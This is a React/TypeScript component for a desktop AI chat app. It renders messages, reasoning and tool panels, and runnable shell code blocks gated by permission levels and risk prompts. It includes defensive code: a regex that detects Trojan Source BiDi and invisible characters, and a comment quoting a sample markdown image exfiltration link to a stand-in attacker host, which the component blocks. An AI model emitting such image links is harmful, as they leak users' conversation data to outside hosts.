import {
  BookOpen,
  Brain,
  Check,
  ChevronDown,
  ChevronLeft,
  ChevronRight,
  ChevronUp,
  Copy,
  Eye,
  Gauge,
  GitFork,
  Hash,
  Pencil,
  Play,
  RotateCcw,
  Send,
  ShieldAlert,
  Trash2,
  Volume2,
  VolumeX,
  WrapText,
  Wrench,
} from "lucide-react";
import { useEffect, useMemo, useState, type ReactNode } from "react";
import ReactMarkdown from "react-markdown";
import rehypeSanitize from "rehype-sanitize";
import remarkGfm from "remark-gfm";
import { formatMetrics } from "../lib/exportMarkdown";
import {
  isAllowedMarkdownImageSrc,
  sanitizeMarkdownLinkHref,
} from "../lib/markdownSafety";
import { tokenizeCodeLine } from "../lib/syntaxHighlight";
import { tauriApi } from "../lib/tauri";
import { splitThinkBlocks } from "../lib/thinkParser";
import { useChatStore } from "../store/chatStore";
import { TaskProgressCard } from "./TaskProgressCard";
import type {
  ChatMessage,
  CommandRisk,
  PermissionLevel,
  ShellExecResult,
} from "../types/llm";

interface MessageBubbleProps {
  message: ChatMessage;
  isLight: boolean;
  permissionLevel?: PermissionLevel;
  isStreaming?: boolean;
  canRegenerate?: boolean;
  onRegenerate?: () => void;
  onEditResend?: (messageId: string, newContent: string) => void;
  onDelete?: (messageId: string) => void;
  onFork?: (messageId: string) => void;
  onSwitchBranch?: (targetMessageId: string) => void;
  onSendCommandOutput?: (formattedOutput: string) => void;
}

function BranchNav({
  message,
  disabled,
  isLight,
  onSwitchBranch,
}: {
  message: ChatMessage;
  disabled: boolean;
  isLight: boolean;
  onSwitchBranch?: (targetId: string) => void;
}) {
  if (message.siblingCount <= 1 || !onSwitchBranch) return null;
  const idx = message.siblingIndex;
  const total = message.siblingCount;
  const prevId = idx > 0 ? message.siblingIds[idx - 1] : null;
  const nextId = idx + 1 < total ? message.siblingIds[idx + 1] : null;

  return (
    <span
      className={`inline-flex items-center gap-0.5 rounded-md border px-1 py-0.5 font-mono text-[11px] ${
        isLight
          ? "border-black/10 bg-zinc-100 text-zinc-600"
          : "border-white/10 bg-white/[0.04] text-zinc-400"
      }`}
    >
      <button
        type="button"
        disabled={disabled || !prevId}
        onClick={() => prevId && onSwitchBranch(prevId)}
        className="rounded p-0.5 hover:text-zinc-100 disabled:opacity-30"
        title="Previous branch"
      >
        <ChevronLeft className="h-3 w-3" />
      </button>
      <span className="px-0.5">
        {idx + 1}/{total}
      </span>
      <button
        type="button"
        disabled={disabled || !nextId}
        onClick={() => nextId && onSwitchBranch(nextId)}
        className="rounded p-0.5 hover:text-zinc-100 disabled:opacity-30"
        title="Next branch"
      >
        <ChevronRight className="h-3 w-3" />
      </button>
    </span>
  );
}

const SHELL_LANGS = new Set([
  "powershell",
  "ps1",
  "pwsh",
  "bash",
  "sh",
  "shell",
  "zsh",
  "cmd",
  "bat",
]);

function CodeBlock({
  language,
  code,
  permissionLevel = "off",
  defaultLineNumbers = true,
  onSendCommandOutput,
}: {
  language: string;
  code: string;
  permissionLevel?: PermissionLevel;
  defaultLineNumbers?: boolean;
  onSendCommandOutput?: (formattedOutput: string) => void;
}) {
  const [copied, setCopied] = useState(false);
  const [wrap, setWrap] = useState(false);
  const [showLineNumbers, setShowLineNumbers] = useState(defaultLineNumbers);
  const [collapsed, setCollapsed] = useState(false);
  const [running, setRunning] = useState(false);
  const [pendingConfirm, setPendingConfirm] = useState<CommandRisk | null>(null);
  const [execResult, setExecResult] = useState<ShellExecResult | null>(null);
  const [execError, setExecError] = useState<string | null>(null);

  useEffect(() => {
    setShowLineNumbers(defaultLineNumbers);
  }, [defaultLineNumbers]);

  const lines = useMemo(() => code.split("\n"), [code]);
  const lineCount = lines.length;
  const isFoldable = lineCount > 24;
  const visibleLines = collapsed ? lines.slice(0, 12) : lines;
  const tokenizedLines = useMemo(
    () => visibleLines.map((line) => tokenizeCodeLine(line, language)),
    [visibleLines, language],
  );
  const langLower = language.toLowerCase();
  const isShell = SHELL_LANGS.has(langLower);
  const canRun = isShell && permissionLevel !== "off" && code.trim().length > 0;
  // Trojan Source / Unicode BiDi 制御文字・ゼロ幅文字の視覚偽装を検知
  const hasBidiOrInvisible = /[\u200B-\u200F\u202A-\u202E\u2066-\u2069\uFEFF\u061C]/.test(
    code,
  );
  const canPreview =
    code.trim().length > 0 &&
    (langLower === "html" ||
      langLower === "htm" ||
      langLower === "svg" ||
      (langLower === "xml" && code.trim().startsWith("<svg")));

  const handleCopy = async () => {
    try {
      await navigator.clipboard.writeText(code);
      setCopied(true);
      setTimeout(() => setCopied(false), 1500);
    } catch {
      // クリップボード権限拒否時は無視
    }
  };

  const runNow = async (approvedByUser: boolean) => {
    setRunning(true);
    setExecError(null);
    setPendingConfirm(null);
    try {
      const res = await tauriApi.executeShellCommand(code, approvedByUser);
      setExecResult(res);
    } catch (err) {
      setExecError(err instanceof Error ? err.message : String(err));
    } finally {
      setRunning(false);
    }
  };

  const handleRunClick = async () => {
    if (running || !canRun) return;
    setExecError(null);
    if (permissionLevel === "allow_all") {
      await runNow(true);
      return;
    }
    if (permissionLevel === "ask") {
      setPendingConfirm("needs_approval");
      return;
    }
    // auto_review: 静的リスク分類を先に確認
    try {
      const risk = await tauriApi.classifyShellCommand(code);
      if (risk === "safe_read_only") {
        await runNow(false);
      } else {
        setPendingConfirm(risk);
      }
    } catch (err) {
      setExecError(err instanceof Error ? err.message : String(err));
    }
  };

  return (
    <div
      className="my-3 overflow-hidden rounded-lg border"
      style={{
        backgroundColor: "var(--code-bg)",
        borderColor: "var(--code-border)",
        color: "var(--text-primary)",
      }}
    >
      <div
        className="flex items-center justify-between border-b px-3 py-1.5 text-[11px]"
        style={{
          backgroundColor: "var(--code-header)",
          borderColor: "var(--code-border)",
          color: "var(--text-secondary)",
        }}
      >
        <span className="flex items-center gap-2 font-mono">
          <span style={{ color: "var(--text-primary)" }}>
            {language || "plain"}
          </span>
          <span style={{ color: "var(--text-muted)" }}>{lineCount}L</span>
          {hasBidiOrInvisible && (
            <span
              className="rounded bg-rose-500/20 px-1.5 py-0.5 font-sans text-[10px] text-rose-400"
              title="不可視文字または Unicode BiDi 制御文字が含まれています。表示と実際の実行内容が異なる可能性があります。"
            >
              ⚠ 不可視/BiDi文字
            </span>
          )}
        </span>
        <div className="flex items-center gap-1">
          {canPreview && (
            <button
              type="button"
              onClick={() =>
                useChatStore.getState().setActiveArtifact({
                  title:
                    langLower === "svg" || langLower === "xml"
                      ? "SVG Preview"
                      : "HTML Artifact",
                  language: langLower === "xml" ? "svg" : langLower,
                  code,
                })
              }
              className="flex items-center gap-1 rounded px-1.5 py-0.5 text-sky-400 transition hover:bg-black/10 dark:hover:bg-white/[0.08]"
              title="サンドボックス内でインタラクティブにプレビュー表示"
            >
              <Eye className="h-3 w-3" />
              Preview
            </button>
          )}
          {canRun && (
            <button
              type="button"
              disabled={running}
              onClick={() => void handleRunClick()}
              className="flex items-center gap-1 rounded px-1.5 py-0.5 text-emerald-500 transition hover:bg-black/10 disabled:opacity-40 dark:text-emerald-400 dark:hover:bg-white/[0.08]"
              title="現在の権限ポリシーに従ってコマンドを実行"
            >
              <Play className="h-3 w-3 fill-current" />
              {running ? "Running..." : "Run"}
            </button>
          )}
          {isFoldable && (
            <button
              type="button"
              onClick={() => setCollapsed((c) => !c)}
              className="flex items-center gap-0.5 rounded px-1.5 py-0.5 transition hover:opacity-100"
              style={{ color: "var(--text-secondary)" }}
              title={collapsed ? "コードを展開" : "コードを折りたたむ"}
            >
              {collapsed ? (
                <ChevronDown className="h-3 w-3" />
              ) : (
                <ChevronUp className="h-3 w-3" />
              )}
            </button>
          )}
          <button
            type="button"
            onClick={() => setShowLineNumbers((v) => !v)}
            className="flex items-center gap-1 rounded px-1.5 py-0.5 transition"
            style={{
              color: showLineNumbers ? "var(--accent)" : "var(--text-muted)",
              backgroundColor: showLineNumbers
                ? "var(--accent-soft)"
                : "transparent",
            }}
            title="行番号表示切替"
          >
            <Hash className="h-3 w-3" />
          </button>
          <button
            type="button"
            onClick={() => setWrap((w) => !w)}
            className="flex items-center gap-1 rounded px-1.5 py-0.5 transition"
            style={{
              color: wrap ? "var(--accent)" : "var(--text-muted)",
              backgroundColor: wrap ? "var(--accent-soft)" : "transparent",
            }}
            title="折り返し表示切替"
          >
            <WrapText className="h-3 w-3" />
          </button>
          <button
            type="button"
            onClick={() => void handleCopy()}
            className="flex items-center gap-1 rounded px-1.5 py-0.5 transition hover:opacity-100"
            style={{ color: "var(--text-secondary)" }}
          >
            {copied ? (
              <>
                <Check className="h-3 w-3 text-emerald-500" />
                Copied
              </>
            ) : (
              <>
                <Copy className="h-3 w-3" />
                Copy
              </>
            )}
          </button>
        </div>
      </div>

      <pre
        className={`!my-0 !rounded-none !border-0 !bg-transparent py-2.5 text-xs leading-[1.6] ${
          wrap ? "whitespace-pre-wrap break-all" : "overflow-x-auto"
        }`}
      >
        <code className="block min-w-full">
          {tokenizedLines.map((toks, idx) => (
            <div key={idx} className="flex px-3">
              {showLineNumbers && (
                <span
                  className="mr-3.5 inline-block w-7 shrink-0 select-none text-right font-mono text-[10.5px]"
                  style={{ color: "var(--code-gutter)" }}
                >
                  {idx + 1}
                </span>
              )}
              <span className="flex-1">
                {toks.length === 0 ? (
                  "\n"
                ) : (
                  toks.map((t, ti) =>
                    t.kind === "plain" ? (
                      <span key={ti}>{t.text}</span>
                    ) : (
                      <span key={ti} className={`syn-${t.kind}`}>
                        {t.text}
                      </span>
                    ),
                  )
                )}
              </span>
            </div>
          ))}
        </code>
      </pre>

      {collapsed && isFoldable && (
        <button
          type="button"
          onClick={() => setCollapsed(false)}
          className="flex w-full items-center justify-center gap-1 border-t py-1.5 text-[11px] font-medium transition hover:opacity-90"
          style={{
            backgroundColor: "var(--code-header)",
            borderColor: "var(--code-border)",
            color: "var(--text-secondary)",
          }}
        >
          <ChevronDown className="h-3 w-3" />
          残り {lineCount - 12} 行を展開
        </button>
      )}

      {pendingConfirm && (
        <div
          className={`flex flex-wrap items-center justify-between gap-2 border-t px-3.5 py-2 text-xs ${
            pendingConfirm === "high_risk"
              ? "border-rose-500/30 bg-rose-500/10 text-rose-400"
              : "border-amber-500/30 bg-amber-500/10 text-amber-400"
          }`}
        >
          <span className="flex items-center gap-1.5">
            <ShieldAlert className="h-3.5 w-3.5 shrink-0" />
            {pendingConfirm === "high_risk"
              ? "自動レビュー警告: 破壊的操作または高リスクコマンドです。本当に実行しますか？"
              : "このコマンドの実行を承認しますか？"}
          </span>
          <div className="flex items-center gap-1.5">
            <button
              type="button"
              onClick={() => setPendingConfirm(null)}
              className="rounded-md border px-2.5 py-1 text-[11px] transition"
              style={{
                borderColor: "var(--border-strong)",
                color: "var(--text-secondary)",
              }}
            >
              キャンセル
            </button>
            <button
              type="button"
              onClick={() => void runNow(true)}
              className="rounded-md px-2.5 py-1 text-[11px] font-medium transition"
              style={
                pendingConfirm === "high_risk"
                  ? { backgroundColor: "#dc2626", color: "#ffffff" }
                  : {
                      backgroundColor: "var(--accent)",
                      color: "var(--accent-fg)",
                    }
              }
            >
              承認して実行
            </button>
          </div>
        </div>
      )}

      {execError && (
        <div className="border-t border-rose-500/25 bg-rose-500/10 px-3.5 py-2 text-xs text-rose-400">
          {execError}
        </div>
      )}

      {execResult && (
        <div
          className="border-t px-3.5 py-2 font-mono text-[11px]"
          style={{
            borderColor: "var(--code-border)",
            backgroundColor: "var(--bg-statusbar)",
          }}
        >
          <div
            className="mb-1 flex items-center justify-between"
            style={{ color: "var(--text-secondary)" }}
          >
            <span>
              Exit: {execResult.exitCode}
              {execResult.timedOut ? " (timeout)" : ""}
            </span>
            <div className="flex items-center gap-2">
              {onSendCommandOutput && (
                <button
                  type="button"
                  onClick={() => {
                    const parts = [
                      `実行コマンド:\n\`\`\`${language || "shell"}\n${execResult.command}\n\`\`\``,
                      `終了コード: ${execResult.exitCode}${execResult.timedOut ? " (timeout)" : ""}`,
                      execResult.stdout.trim()
                        ? `stdout:\n\`\`\`text\n${execResult.stdout.trim()}\n\`\`\``
                        : null,
                      execResult.stderr.trim()
                        ? `stderr:\n\`\`\`text\n${execResult.stderr.trim()}\n\`\`\``
                        : null,
                    ].filter(Boolean);
                    onSendCommandOutput(parts.join("\n\n"));
                  }}
                  className="flex items-center gap-1 rounded px-2 py-0.5 text-[10px] font-medium transition"
                  style={{
                    backgroundColor: "var(--accent-soft)",
                    color: "var(--text-primary)",
                  }}
                >
                  <Send className="h-2.5 w-2.5" />
                  結果を AI へ送信
                </button>
              )}
              <button
                type="button"
                onClick={() => setExecResult(null)}
                className="text-[10px] hover:opacity-100"
              >
                閉じる
              </button>
            </div>
          </div>
          {execResult.stdout && (
            <pre className="!my-0 max-h-48 overflow-auto whitespace-pre-wrap text-zinc-200">
              {execResult.stdout}
            </pre>
          )}
          {execResult.stderr && (
            <pre className="!my-1 max-h-36 overflow-auto whitespace-pre-wrap text-rose-300">
              {execResult.stderr}
            </pre>
          )}
        </div>
      )}
    </div>
  );
}

function extractText(children: ReactNode): string {
  if (typeof children === "string") return children;
  if (Array.isArray(children)) return children.map(extractText).join("");
  return "";
}

export function MessageBubble({
  message,
  isLight,
  permissionLevel = "off",
  isStreaming = false,
  canRegenerate = false,
  onRegenerate,
  onEditResend,
  onDelete,
  onFork,
  onSwitchBranch,
  onSendCommandOutput,
}: MessageBubbleProps) {
  const [copied, setCopied] = useState(false);
  const [editing, setEditing] = useState(false);
  const [speaking, setSpeaking] = useState(false);
  const [draft, setDraft] = useState(message.content);
  const [toolsOpen, setToolsOpen] = useState(isStreaming);
  const [ragOpen, setRagOpen] = useState(false);
  const [thinkOpen, setThinkOpen] = useState(isStreaming);
  const uiPrefs = useChatStore((s) => s.config?.ui);
  const isUser = message.role === "user";

  const parsed = splitThinkBlocks(message.content, message.reasoning);

  useEffect(() => {
    if (isStreaming && parsed.isThinkingOpen) {
      setThinkOpen(true);
    } else if (!isStreaming && uiPrefs?.autoCollapseThink !== false) {
      setThinkOpen(false);
    }
  }, [isStreaming, parsed.isThinkingOpen, uiPrefs?.autoCollapseThink]);

  useEffect(() => {
    if (!isStreaming) {
      setToolsOpen(false);
    }
  }, [isStreaming]);

  useEffect(() => {
    return () => {
      if (speaking && typeof window !== "undefined" && "speechSynthesis" in window) {
        window.speechSynthesis.cancel();
      }
    };
  }, [speaking]);

  const toggleSpeak = (textToSpeak: string) => {
    if (typeof window === "undefined" || !("speechSynthesis" in window)) return;
    if (speaking) {
      window.speechSynthesis.cancel();
      setSpeaking(false);
      return;
    }
    const clean = textToSpeak.replace(/```[\s\S]*?```/g, " コードブロック ").trim();
    if (!clean) return;
    window.speechSynthesis.cancel();
    const utterance = new SpeechSynthesisUtterance(clean);
    utterance.lang = "ja-JP";
    utterance.onend = () => setSpeaking(false);
    utterance.onerror = () => setSpeaking(false);
    setSpeaking(true);
    window.speechSynthesis.speak(utterance);
  };

  const handleCopy = async () => {
    try {
      await navigator.clipboard.writeText(message.content);
      setCopied(true);
      setTimeout(() => setCopied(false), 1500);
    } catch {
      // クリップボード権限拒否時は無視
    }
  };

  const handleSubmitEdit = () => {
    const trimmed = draft.trim();
    if (!trimmed || !onEditResend) return;
    setEditing(false);
    onEditResend(message.id, trimmed);
  };

  if (isUser) {
    return (
      <div className="group flex flex-col items-end">
        {editing ? (
          <div
            className={`w-full max-w-[85%] rounded-lg border p-3 ${
              isLight
                ? "border-black/15 bg-white"
                : "border-white/15 bg-[#1b1c20]"
            }`}
          >
            <textarea
              value={draft}
              onChange={(e) => setDraft(e.target.value)}
              rows={3}
              autoFocus
              className={`w-full resize-y rounded-md border p-2.5 text-sm outline-none ${
                isLight
                  ? "border-black/10 bg-zinc-50 text-zinc-900 focus:border-black/25"
                  : "border-white/10 bg-[#121316] text-zinc-100 focus:border-white/25"
              }`}
            />
            <div className="mt-2 flex justify-end gap-2">
              <button
                type="button"
                onClick={() => {
                  setEditing(false);
                  setDraft(message.content);
                }}
                className={`rounded-md border px-3 py-1 text-xs transition-colors duration-75 ${
                  isLight
                    ? "border-black/10 text-zinc-700 hover:bg-zinc-100"
                    : "border-white/10 text-zinc-300 hover:bg-white/[0.06]"
                }`}
              >
                キャンセル
              </button>
                <button
                  type="button"
                  onClick={handleSubmitEdit}
                  className="rounded-md px-3 py-1 text-xs font-medium transition-opacity duration-75 hover:opacity-90"
                  style={{
                    backgroundColor: "var(--accent)",
                    color: "var(--accent-fg)",
                  }}
                >
                  分岐して再送信
                </button>
            </div>
          </div>
        ) : (
          <>
            {message.images && message.images.length > 0 && (
              <div className="mb-1.5 flex flex-wrap justify-end gap-1.5">
                {message.images.map((img, i) => (
                  <img
                    key={`${img.name}-${i}`}
                    src={img.dataUrl}
                    alt={img.name}
                    className="max-h-44 max-w-[220px] rounded-lg border border-white/10 object-cover"
                  />
                ))}
              </div>
            )}
            {message.content && (
              <div
                className="max-w-[82%] whitespace-pre-wrap break-words rounded-lg px-3.5 py-2 leading-relaxed"
                style={{
                  backgroundColor: "var(--user-bubble)",
                  color: "var(--text-primary)",
                }}
              >
                {message.content}
              </div>
            )}
            {!isStreaming && (
              <div className="mt-1.5 flex items-center gap-2.5 text-[11px] text-zinc-500 opacity-0 transition group-hover:opacity-100">
                <BranchNav
                  message={message}
                  disabled={isStreaming}
                  isLight={isLight}
                  onSwitchBranch={onSwitchBranch}
                />
                <button
                  type="button"
                  onClick={() => void handleCopy()}
                  className="flex items-center gap-1 hover:text-zinc-200"
                >
                  {copied ? (
                    <Check className="h-3 w-3 text-emerald-400" />
                  ) : (
                    <Copy className="h-3 w-3" />
                  )}
                  {copied ? "Copied" : "Copy"}
                </button>
                {onEditResend && (
                  <button
                    type="button"
                    onClick={() => {
                      setDraft(message.content);
                      setEditing(true);
                    }}
                    className="flex items-center gap-1 hover:text-zinc-200"
                  >
                    <Pencil className="h-3 w-3" />
                    Edit
                  </button>
                )}
                {onDelete && (
                  <button
                    type="button"
                    onClick={() => onDelete(message.id)}
                    className="flex items-center gap-1 hover:text-rose-400"
                  >
                    <Trash2 className="h-3 w-3" />
                    Delete
                  </button>
                )}
              </div>
            )}
          </>
        )}
      </div>
    );
  }

  const metricsText = formatMetrics(message.metrics);
  const ragSources = message.ragSources ?? [];
  const toolCalls = message.toolCalls ?? [];

  // OpenCode / Bionic スタイル: 枠なしリーディングカラム＋1行モノスペースアコーディオン
  return (
    <div className="group flex flex-col">
      {message.routeDecision && (
        <div
          className="mb-1.5 flex items-center gap-1.5 font-mono text-[11px] tabular-nums"
          style={{ color: "var(--text-muted)" }}
          title={
            message.routeDecision.fallbackReason
              ? `Auto-Router フォールバック: ${message.routeDecision.fallbackReason}`
              : `Auto-Router 判定: ${message.routeDecision.route} (${message.routeDecision.latencyMs}ms)`
          }
        >
          <span>
            Auto →{" "}
            <span style={{ color: "var(--text-secondary)" }}>
              {message.routeDecision.route}
            </span>
            {message.routeDecision.appliedOverrides.length > 0
              ? ` · ${message.routeDecision.appliedOverrides.join(" · ")}`
              : ""}
            {message.routeDecision.route === "fallback" &&
            message.routeDecision.fallbackReason
              ? ` (${message.routeDecision.fallbackReason})`
              : ` (${message.routeDecision.latencyMs}ms)`}
          </span>
        </div>
      )}

      {message.taskProgress && (
        <TaskProgressCard
          progress={message.taskProgress}
          isStreaming={isStreaming}
        />
      )}

      {toolCalls.length > 0 && (
        <div className="mb-2.5 text-xs">
          <button
            type="button"
            onClick={() => setToolsOpen((v) => !v)}
            className="flex items-center gap-1.5 py-0.5 font-mono text-[11.5px] transition-colors duration-100 hover:opacity-100"
            style={{ color: "var(--text-secondary)" }}
            aria-expanded={toolsOpen}
          >
            {toolsOpen ? (
              <ChevronDown
                className="h-3.5 w-3.5 shrink-0"
                style={{ color: "var(--text-muted)" }}
              />
            ) : (
              <ChevronRight
                className="h-3.5 w-3.5 shrink-0"
                style={{ color: "var(--text-muted)" }}
              />
            )}
            <Wrench
              className="h-3 w-3 shrink-0"
              style={{ color: "var(--text-muted)" }}
            />
            <span>ツール実行 ({toolCalls.length})</span>
          </button>
          <div className="accordion-grid" data-open={toolsOpen}>
            <div className="accordion-inner">
              <div
                className="ml-1.5 mt-1.5 space-y-2 border-l pl-3.5 py-0.5"
                style={{ borderColor: "var(--border-strong)" }}
              >
                {toolCalls.map((tc, idx) => (
                  <div
                    key={`${tc.name}-${idx}`}
                    className="font-mono text-[11px]"
                  >
                    <div className="flex items-center justify-between gap-2">
                      <span
                        className="flex items-center gap-1.5 font-medium"
                        style={{ color: "var(--text-primary)" }}
                      >
                        <span
                          className={`h-1.5 w-1.5 rounded-full ${
                            tc.ok ? "bg-emerald-400" : "bg-rose-400"
                          }`}
                        />
                        {tc.name}
                      </span>
                      <span
                        className="text-[10px]"
                        style={{ color: "var(--text-muted)" }}
                      >
                        {tc.ok ? "ok" : "error"}
                      </span>
                    </div>
                    {tc.arguments && (
                      <div
                        className="mt-0.5 truncate text-[10.5px]"
                        style={{ color: "var(--text-muted)" }}
                      >
                        {tc.arguments}
                      </div>
                    )}
                    {tc.result && (
                      <pre
                        className="!my-1 max-h-36 overflow-auto whitespace-pre-wrap rounded border px-2 py-1.5 text-[10.5px]"
                        style={{
                          backgroundColor: "var(--code-bg)",
                          borderColor: "var(--border-subtle)",
                          color: "var(--text-secondary)",
                        }}
                      >
                        {tc.result}
                      </pre>
                    )}
                  </div>
                ))}
              </div>
            </div>
          </div>
        </div>
      )}

      {ragSources.length > 0 && (
        <div className="mb-2.5 text-xs">
          <button
            type="button"
            onClick={() => setRagOpen((v) => !v)}
            className="flex items-center gap-1.5 py-0.5 font-mono text-[11.5px] transition-colors duration-100 hover:opacity-100"
            style={{ color: "var(--text-secondary)" }}
            aria-expanded={ragOpen}
          >
            {ragOpen ? (
              <ChevronDown
                className="h-3.5 w-3.5 shrink-0"
                style={{ color: "var(--text-muted)" }}
              />
            ) : (
              <ChevronRight
                className="h-3.5 w-3.5 shrink-0"
                style={{ color: "var(--text-muted)" }}
              />
            )}
            <BookOpen
              className="h-3 w-3 shrink-0"
              style={{ color: "var(--text-muted)" }}
            />
            <span>参照ドキュメント ({ragSources.length})</span>
          </button>
          <div className="accordion-grid" data-open={ragOpen}>
            <div className="accordion-inner">
              <div
                className="ml-1.5 mt-1.5 space-y-2 border-l pl-3.5 py-0.5"
                style={{ borderColor: "var(--border-strong)" }}
              >
                {ragSources.map((src) => (
                  <div
                    key={`${src.docPath}#${src.chunkIndex}`}
                    className="text-[11px]"
                  >
                    <div className="flex justify-between font-mono">
                      <span
                        className="truncate font-medium"
                        style={{ color: "var(--text-primary)" }}
                      >
                        {src.docName} #{src.chunkIndex}
                      </span>
                      <span style={{ color: "var(--text-muted)" }}>
                        {src.score.toFixed(2)}
                      </span>
                    </div>
                    <p
                      className="mt-0.5 line-clamp-2"
                      style={{ color: "var(--text-muted)" }}
                    >
                      {src.snippet}
                    </p>
                  </div>
                ))}
              </div>
            </div>
          </div>
        </div>
      )}

      {parsed.reasoning && (
        <div className="mb-2.5 text-xs">
          <button
            type="button"
            onClick={() => setThinkOpen((v) => !v)}
            className="flex items-center gap-1.5 py-0.5 font-mono text-[11.5px] transition-colors duration-100 hover:opacity-100"
            style={{ color: "var(--text-secondary)" }}
            aria-expanded={thinkOpen}
          >
            {thinkOpen ? (
              <ChevronDown
                className="h-3.5 w-3.5 shrink-0"
                style={{ color: "var(--text-muted)" }}
              />
            ) : (
              <ChevronRight
                className="h-3.5 w-3.5 shrink-0"
                style={{ color: "var(--text-muted)" }}
              />
            )}
            <Brain
              className="h-3 w-3 shrink-0"
              style={{ color: "var(--text-muted)" }}
            />
            <span>
              {isStreaming && parsed.isThinkingOpen
                ? "思考中..."
                : "思考プロセス"}
            </span>
            <span
              className="text-[10.5px] tabular-nums"
              style={{ color: "var(--text-muted)" }}
            >
              · {parsed.reasoning.length} chars
            </span>
          </button>
          <div className="accordion-grid" data-open={thinkOpen}>
            <div className="accordion-inner">
              <div
                className="ml-1.5 mt-1.5 whitespace-pre-wrap break-words border-l pl-3.5 py-0.5 text-[12px] leading-relaxed"
                style={{
                  borderColor: "var(--border-strong)",
                  color: "var(--text-secondary)",
                }}
              >
                {parsed.reasoning}
              </div>
            </div>
          </div>
        </div>
      )}

      <div className="markdown-body break-words leading-7">
        {parsed.content ? (
          <ReactMarkdown
            remarkPlugins={[remarkGfm]}
            rehypePlugins={[rehypeSanitize]}
            components={{
              code({ className, children, ...rest }) {
                const match = /language-([\w-]+)/.exec(className || "");
                const raw = extractText(children).replace(/\n$/, "");
                const isBlock = Boolean(match) || raw.includes("\n");
                if (isBlock) {
                  return (
                    <CodeBlock
                      language={match?.[1] ?? ""}
                      code={raw}
                      permissionLevel={permissionLevel}
                      defaultLineNumbers={
                        uiPrefs?.showCodeLineNumbers ?? true
                      }
                      onSendCommandOutput={onSendCommandOutput}
                    />
                  );
                }
                return (
                  <code className={className} {...rest}>
                    {children}
                  </code>
                );
              },
              pre({ children }) {
                return <>{children}</>;
              },
              a({ href, children }) {
                const safeHref = sanitizeMarkdownLinkHref(href);
                if (!safeHref) {
                  return <span className="text-zinc-400">{children}</span>;
                }
                return (
                  <a
                    href={safeHref}
                    rel="noopener noreferrer"
                    onClick={(e) => {
                      // Tauri WebView ウィンドウ自体の外部遷移を防ぎ、安全に URL コピーのみ行う
                      e.preventDefault();
                      void navigator.clipboard?.writeText(safeHref).catch(() => {});
                    }}
                    title={`クリックで URL をコピー（WebView 内の直接遷移を無効化）: ${safeHref}`}
                    className="cursor-pointer underline decoration-sky-400/60 underline-offset-2 hover:text-sky-300"
                  >
                    {children}
                  </a>
                );
              },
              img({ src, alt }) {
                // 外部画像タグによる会話内容のクエリ流出 (![x](https://attacker/leak?...)) を React 層でも遮断
                if (!isAllowedMarkdownImageSrc(src)) {
                  return (
                    <span className="inline-block rounded border border-white/10 bg-white/[0.04] px-2 py-0.5 font-mono text-[11px] text-zinc-400">
                      [外部画像をブロック: {alt || "image"}]
                    </span>
                  );
                }
                return (
                  <img
                    src={src}
                    alt={alt ?? "image"}
                    className="my-2 max-h-80 rounded-xl border border-white/10"
                  />
                );
              },
            }}
          >
            {parsed.content}
          </ReactMarkdown>
        ) : isStreaming ? (
          <span className="streaming-caret" aria-label="生成中" />
        ) : null}
      </div>

      {!isStreaming &&
        (message.content || metricsText || message.siblingCount > 1) && (
          <div className="mt-2.5 flex flex-wrap items-center justify-between gap-3 text-[11px] text-zinc-500">
            <div className="flex items-center gap-3 opacity-75 transition group-hover:opacity-100">
              <BranchNav
                message={message}
                disabled={isStreaming}
                isLight={isLight}
                onSwitchBranch={onSwitchBranch}
              />

              {message.content && (
                <button
                  type="button"
                  onClick={() => void handleCopy()}
                  className="flex items-center gap-1 hover:text-zinc-200"
                  title="Copy response"
                >
                  {copied ? (
                    <>
                      <Check className="h-3.5 w-3.5 text-emerald-400" />
                      Copied
                    </>
                  ) : (
                    <>
                      <Copy className="h-3.5 w-3.5" />
                      Copy
                    </>
                  )}
                </button>
              )}

              {parsed.content && (
                <button
                  type="button"
                  onClick={() => toggleSpeak(parsed.content)}
                  className={`flex items-center gap-1 hover:text-zinc-200 ${
                    speaking ? "text-sky-400" : ""
                  }`}
                  title={speaking ? "読み上げを停止" : "音声で読み上げ (Web Speech TTS)"}
                >
                  {speaking ? (
                    <>
                      <VolumeX className="h-3.5 w-3.5" />
                      停止
                    </>
                  ) : (
                    <>
                      <Volume2 className="h-3.5 w-3.5" />
                      読み上げ
                    </>
                  )}
                </button>
              )}

              {canRegenerate && onRegenerate && (
                <button
                  type="button"
                  onClick={onRegenerate}
                  className="flex items-center gap-1 hover:text-zinc-200"
                  title="Regenerate (creates new branch)"
                >
                  <RotateCcw className="h-3.5 w-3.5" />
                  再生成
                </button>
              )}

              {onFork && (
                <button
                  type="button"
                  onClick={() => onFork(message.id)}
                  className="flex items-center gap-1 hover:text-zinc-200"
                  title="ここまでの会話を新しいチャットとして複製"
                >
                  <GitFork className="h-3.5 w-3.5" />
                  複製
                </button>
              )}

              {onDelete && (
                <button
                  type="button"
                  onClick={() => onDelete(message.id)}
                  className="flex items-center gap-1 hover:text-rose-400"
                  title="Delete branch"
                >
                  <Trash2 className="h-3.5 w-3.5" />
                  削除
                </button>
              )}
            </div>

            {metricsText && (
              <span className="flex items-center gap-1 font-mono text-[11px] text-zinc-500">
                <Gauge className="h-3 w-3 text-zinc-500" />
                {metricsText}
              </span>
            )}
          </div>
        )}
    </div>
  );
}
